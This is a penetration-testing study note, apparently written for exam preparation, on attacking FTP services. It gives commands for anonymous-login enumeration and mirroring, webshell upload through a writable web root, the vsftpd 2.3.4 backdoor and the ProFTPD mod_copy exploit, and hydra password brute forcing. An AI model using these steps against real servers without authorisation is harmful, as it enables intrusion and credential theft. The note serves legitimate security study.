---
tags: [service]
---
# 21 - FTP

> File Transfer Protocol. Cheap wins: anonymous login and version CVEs.
> Related: [[Service Enumeration Methodology]] · [[File Transfers]]

## What it is
Plaintext file transfer. Control channel on 21, data channel negotiated separately (active vs passive mode —
passive is what you almost always want through firewalls). Because it's plaintext, creds are sniffable and
often reused elsewhere.

## First moves
```bash
nmap -p21 -sC -sV --script "ftp-anon,ftp-syst" $IP    # -sC already tries anon
ftp $IP            # login: anonymous / password: anything (email) or blank
```
Inside the ftp prompt:
```
ls -la            # list ALL incl hidden
binary            # set binary mode BEFORE downloading non-text (or files corrupt)
get <file>
mget *            # grab everything
put <file>        # can you WRITE? (huge — see below)
```
Non-interactive full mirror:
```bash
wget -r ftp://anonymous:anonymous@$IP/     # recursively pull everything
```

## What to look for
- **Anonymous read** → download *everything*, then read it all: source code, configs, backups (`.bak`, `.old`,
  `.zip`), credentials, SSH keys, database dumps. FTP is a classic "the source code was just sitting there" box.
- **Anonymous write** (`put` works) → can you write to a directory that a *web server* serves? If FTP root ==
  web root, upload a webshell and browse to it. → [[File Upload Attacks]] · [[Reverse and Bind Shells]]
- **The exact server + version** → CVEs (see below).
- **Usernames** in file ownership / content → feed [[Password Attacks MOC]].

## Version-specific exploits  #rabbit-hole
- **vsftpd 2.3.4** — famous backdoor. A username ending in `:)` opens a root shell on port 6200.
  `nmap --script ftp-vsftpd-backdoor -p21 $IP`, or manual: connect, `USER x:)`, `PASS x`, then `nc $IP 6200`.
- **ProFTPD 1.3.5** — mod_copy `SITE CPFR/CPTO` lets you copy files around the filesystem unauthenticated
  (e.g. copy an SSH key into a served dir, or copy a webshell into web root). CVE-2015-3306.
- **ProFTPD 1.3.3c** — backdoor RCE.
- Always `searchsploit <server> <version>`.

## Credential attacks
FTP allows brute force (no lockout typically):
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://$IP -t 4
```
Only brute force when you have a *reason* (a known user, a weak-password hint). Blind rockyou brute is usually
a [[Time Management and Exam Strategy|time sink]] — prefer creds you found elsewhere.

## Pitfalls
- Forgetting `binary` mode → corrupted downloads of zips/keys.
- Skipping FTP because "it's just anonymous" without actually reading every downloaded file.
- Missing `put` capability — always test whether you can write.
